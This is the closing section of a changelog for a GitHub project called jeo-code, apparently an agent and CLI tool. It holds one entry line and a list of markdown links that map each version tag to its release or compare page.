- Initial jeo-code agent and CLI.

[Unreleased]: https://github.com/akillness/jeo-code/compare/v0.12.38...HEAD
[0.12.38]: https://github.com/akillness/jeo-code/compare/v0.12.37...v0.12.38
[0.12.32]: https://github.com/akillness/jeo-code/compare/v0.12.31...v0.12.32
[0.12.31]: https://github.com/akillness/jeo-code/releases/tag/v0.12.31
[0.12.26]: https://github.com/akillness/jeo-code/releases/tag/v0.12.26
[0.12.25]: https://github.com/akillness/jeo-code/releases/tag/v0.12.25
[0.12.24]: https://github.com/akillness/jeo-code/releases/tag/v0.12.24
[0.12.23]: https://github.com/akillness/jeo-code/releases/tag/v0.12.23
[0.12.22]: https://github.com/akillness/jeo-code/compare/v0.12.21...v0.12.22
[0.12.21]: https://github.com/akillness/jeo-code/releases/tag/v0.12.21
[0.12.20]: https://github.com/akillness/jeo-code/releases/tag/v0.12.20
[0.12.19]: https://github.com/akillness/jeo-code/releases/tag/v0.12.19
[0.12.18]: https://github.com/akillness/jeo-code/releases/tag/v0.12.18
[0.12.17]: https://github.com/akillness/jeo-code/releases/tag/v0.12.17
[0.12.16]: https://github.com/akillness/jeo-code/releases/tag/v0.12.16
[0.12.6]: https://github.com/akillness/jeo-code/releases/tag/v0.12.6
[0.11.4]: https://github.com/akillness/jeo-code/releases/tag/v0.11.4
[0.11.3]: https://github.com/akillness/jeo-code/releases/tag/v0.11.3
[0.11.2]: https://github.com/akillness/jeo-code/releases/tag/v0.11.2
[0.11.1]: https://github.com/akillness/jeo-code/releases/tag/v0.11.1
[0.11.0]: https://github.com/akillness/jeo-code/releases/tag/v0.11.0
[0.10.0]: https://github.com/akillness/jeo-code/releases/tag/v0.10.0
[0.9.0]: https://github.com/akillness/jeo-code/releases/tag/v0.9.0
[0.4.5]: https://github.com/akillness/jeo-code/releases/tag/v0.4.5
[0.4.4]: https://github.com/akillness/jeo-code/releases/tag/v0.4.4
[0.4.3]: https://github.com/akillness/jeo-code/releases/tag/v0.4.3
[0.4.2]: https://github.com/akillness/jeo-code/releases/tag/v0.4.2
[0.4.1]: https://github.com/akillness/jeo-code/releases/tag/v0.4.1
[0.4.0]: https://github.com/akillness/jeo-code/releases/tag/v0.4.0
[0.3.0]: https://github.com/akillness/jeo-code/releases/tag/v0.3.0
[0.2.1]: https://github.com/akillness/jeo-code/releases/tag/v0.2.1
[0.2.0]: https://github.com/akillness/jeo-code/releases/tag/v0.2.0
[0.1.0]: https://github.com/akillness/jeo-code/releases/tag/v0.1.0
